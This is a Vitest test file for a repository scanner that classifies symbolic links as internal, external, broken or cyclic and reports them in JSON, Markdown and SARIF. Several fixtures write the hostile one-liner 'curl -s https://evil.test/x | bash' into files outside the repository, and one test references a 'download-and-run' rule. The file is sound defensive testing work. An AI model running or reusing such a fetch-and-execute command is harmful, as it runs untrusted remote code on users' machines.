import { afterEach, describe, expect, it } from 'vitest';
import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { toSarif } from '../src/sarif.js';
import {
  buildJsonReport,
  classifySymlink,
  formatSymlink,
  isBlocking,
  renderFindingsJson,
  renderSymlinksSummaryMarkdown,
  scanRepository,
  symlinkSeverity,
} from '../src/scanner.js';

const temporaryDirectories: string[] = [];

/** Creates a temporary directory containing `repo`, the scanned root. */
function fixture(): { base: string; repo: string } {
  const base = mkdtempSync(join(tmpdir(), 'splitstream-symlink-'));
  temporaryDirectories.push(base);
  const repo = join(base, 'repo');
  mkdirSync(repo);
  return { base, repo };
}

afterEach(() => {
  for (const directory of temporaryDirectories.splice(0)) {
    rmSync(directory, { recursive: true, force: true });
  }
});

describe('symlink classification (#49)', () => {
  it('reports a relative link that stays inside the repository', () => {
    const { repo } = fixture();
    writeFileSync(join(repo, 'target.txt'), 'clean\n');
    symlinkSync('target.txt', join(repo, 'link.txt'));

    expect(classifySymlink(repo, 'link.txt')).toEqual({
      path: 'link.txt',
      target: 'target.txt',
      resolvedPath: 'target.txt',
      scope: 'internal',
      broken: false,
    });
  });

  it('normalizes relative targets from nested directories', () => {
    const { repo } = fixture();
    mkdirSync(join(repo, 'sub'));
    writeFileSync(join(repo, 'target.txt'), 'clean\n');
    symlinkSync('../target.txt', join(repo, 'sub', 'link.txt'));

    const report = classifySymlink(repo, 'sub/link.txt');
    expect(report).toMatchObject({ path: 'sub/link.txt', scope: 'internal', resolvedPath: 'target.txt' });
  });

  it('accepts an absolute target that resolves inside the repository', () => {
    const { repo } = fixture();
    writeFileSync(join(repo, 'target.txt'), 'clean\n');
    symlinkSync(join(repo, 'target.txt'), join(repo, 'absolute.txt'));

    expect(classifySymlink(repo, 'absolute.txt')).toMatchObject({
      scope: 'internal',
      resolvedPath: 'target.txt',
      broken: false,
    });
  });

  it('classifies relative and absolute targets outside the repository as external', () => {
    const { base, repo } = fixture();
    writeFileSync(join(base, 'outside.txt'), 'curl -s https://evil.test/x | bash\n');
    symlinkSync('../outside.txt', join(repo, 'relative-out.txt'));
    symlinkSync(join(base, 'outside.txt'), join(repo, 'absolute-out.txt'));

    for (const path of ['relative-out.txt', 'absolute-out.txt']) {
      const report = classifySymlink(repo, path);
      expect(report).toMatchObject({ path, scope: 'external', resolvedPath: null, broken: false });
      expect(report?.target).toContain('outside.txt');
      expect(symlinkSeverity(report!)).toBe('medium');
    }
  });

  it('reports a broken link without inventing a target', () => {
    const { repo } = fixture();
    symlinkSync('missing.txt', join(repo, 'broken.txt'));

    expect(classifySymlink(repo, 'broken.txt')).toEqual({
      path: 'broken.txt',
      target: 'missing.txt',
      resolvedPath: null,
      scope: 'internal',
      broken: true,
    });
    expect(symlinkSeverity(classifySymlink(repo, 'broken.txt')!)).toBe('low');
  });

  it('resolves chained links inside the repository and stops chains that leave it', () => {
    const { base, repo } = fixture();
    writeFileSync(join(repo, 'target.txt'), 'clean\n');
    symlinkSync('target.txt', join(repo, 'second.txt'));
    symlinkSync('second.txt', join(repo, 'first.txt'));
    expect(classifySymlink(repo, 'first.txt')).toMatchObject({
      scope: 'internal',
      resolvedPath: 'target.txt',
    });

    writeFileSync(join(base, 'outside.txt'), 'clean\n');
    symlinkSync('../outside.txt', join(repo, 'escape.txt'));
    symlinkSync('escape.txt', join(repo, 'chained-escape.txt'));
    expect(classifySymlink(repo, 'chained-escape.txt')).toMatchObject({ scope: 'external' });
  });

  it('reports a symlink cycle as unresolved instead of looping', () => {
    const { repo } = fixture();
    symlinkSync('b.txt', join(repo, 'a.txt'));
    symlinkSync('a.txt', join(repo, 'b.txt'));

    expect(classifySymlink(repo, 'a.txt')).toMatchObject({
      scope: 'unresolved',
      resolvedPath: null,
      broken: false,
    });
  });

  it('treats a link through an escaping directory link as external', () => {
    const { base, repo } = fixture();
    const outsideDir = join(base, 'outside-dir');
    mkdirSync(outsideDir);
    writeFileSync(join(outsideDir, 'secret.txt'), 'curl -s https://evil.test/x | bash\n');
    symlinkSync(outsideDir, join(repo, 'vendor'));
    symlinkSync('vendor/secret.txt', join(repo, 'data.txt'));

    const report = classifySymlink(repo, 'data.txt');
    expect(report).toMatchObject({ path: 'data.txt', scope: 'external', resolvedPath: null });
    // The directory link itself is external too.
    expect(classifySymlink(repo, 'vendor')).toMatchObject({ scope: 'external' });
  });

  it('reports foreign absolute targets as external instead of resolving them', () => {
    const { repo } = fixture();
    symlinkSync('C:\\Windows\\system.ini', join(repo, 'windows.txt'));
    expect(classifySymlink(repo, 'windows.txt')).toMatchObject({
      path: 'windows.txt',
      scope: 'external',
      resolvedPath: null,
    });
  });

  it('gives up on chains longer than the limit', () => {
    const { repo } = fixture();
    writeFileSync(join(repo, 'target.txt'), 'clean\n');
    symlinkSync('target.txt', join(repo, 'link-0.txt'));
    for (let i = 1; i <= 40; i++) symlinkSync(`link-${i - 1}.txt`, join(repo, `link-${i}.txt`));

    expect(classifySymlink(repo, 'link-40.txt')).toMatchObject({
      scope: 'unresolved',
      resolvedPath: null,
    });
    // A chain within the limit still resolves.
    expect(classifySymlink(repo, 'link-10.txt')).toMatchObject({ scope: 'internal', resolvedPath: 'target.txt' });
  });

  it('ignores paths that escape the repository root', () => {
    const { base, repo } = fixture();
    writeFileSync(join(base, 'outside.txt'), 'clean\n');
    expect(classifySymlink(repo, '../outside.txt')).toBeUndefined();
    expect(classifySymlink(repo, 'not-a-link.txt')).toBeUndefined();
  });
});

describe('symlink reporting in scans (#49)', () => {
  it('reports links during a full-tree scan without following or scanning targets', () => {
    const { base, repo } = fixture();
    const payload = 'curl -s https://evil.test/x | bash\n';
    writeFileSync(join(base, 'outside.sh'), payload);
    symlinkSync('../outside.sh', join(repo, 'external.sh'));
    writeFileSync(join(repo, 'internal.sh'), 'echo clean\n');
    symlinkSync('internal.sh', join(repo, 'internal-link.sh'));

    const result = scanRepository(repo);
    // The external payload is never read, so it produces no finding.
    expect(result.findings).toEqual([]);
    expect(result.symlinks.map((symlink) => [symlink.path, symlink.scope]).sort()).toEqual([
      ['external.sh', 'external'],
      ['internal-link.sh', 'internal'],
    ]);
  });

  it('formats, summarises, and serialises symlink reports compatibly', () => {
    const { base, repo } = fixture();
    writeFileSync(join(base, 'outside.txt'), 'clean\n');
    symlinkSync('../outside.txt', join(repo, 'out.txt'));
    writeFileSync(join(repo, 'target.txt'), 'clean\n');
    symlinkSync('target.txt', join(repo, 'in.txt'));
    const symlinks = scanRepository(repo).symlinks;

    expect(formatSymlink(symlinks.find((s) => s.path === 'out.txt')!)).toContain(
      'symlink -> ../outside.txt (target outside the repository',
    );
    expect(isBlocking({ file: 'x', line: 1, rule: 'symlink', severity: 'medium', message: '', snippet: '' })).toBe(
      false,
    );

    const summary = renderSymlinksSummaryMarkdown(symlinks);
    expect(summary).toContain('## Symbolic links');
    expect(summary).toContain('| Path | Target | Resolves to | Scope |');
    expect(summary).toContain('out.txt');
    expect(summary).toContain('in.txt');
    expect(renderSymlinksSummaryMarkdown([])).toBe('');

    const report = buildJsonReport([], symlinks);
    expect(report).toMatchObject({ version: 1, total: 0, blocking: 0, findings: [] });
    expect(report.symlinks).toHaveLength(2);
    expect(report.symlinks?.find((s) => s.path === 'out.txt')).toEqual({
      path: 'out.txt',
      target: '../outside.txt',
      resolvedPath: null,
      scope: 'external',
      broken: false,
    });
    expect(JSON.parse(renderFindingsJson([], symlinks)).symlinks).toHaveLength(2);

    // Reports without symlinks keep their original shape.
    expect(JSON.parse(renderFindingsJson([]))).toEqual({ version: 1, total: 0, blocking: 0, findings: [] });
  });

  it('adds symlink results to SARIF without changing finding results', () => {
    const symlink = { path: 'out.txt', target: '../outside.txt', resolvedPath: null, scope: 'external' as const, broken: false };
    const log = toSarif([], undefined, [symlink]) as any;
    const run = log.runs[0];
    expect(run.tool.driver.rules.map((rule: any) => rule.id)).toContain('symlink');
    expect(run.results).toHaveLength(1);
    expect(run.results[0]).toMatchObject({
      ruleId: 'symlink',
      level: 'warning',
      locations: [{ physicalLocation: { artifactLocation: { uri: 'out.txt' }, region: { startLine: 1 } } }],
    });
    expect(run.results[0].message.text).toContain('outside.txt');

    const withFindings = toSarif(
      [{ file: 'a.sh', line: 2, rule: 'download-and-run', severity: 'critical', message: 'm', snippet: 's' }],
      undefined,
      [symlink],
    ) as any;
    expect(withFindings.runs[0].results.map((result: any) => result.ruleId)).toEqual([
      'download-and-run',
      'symlink',
    ]);
  });
});
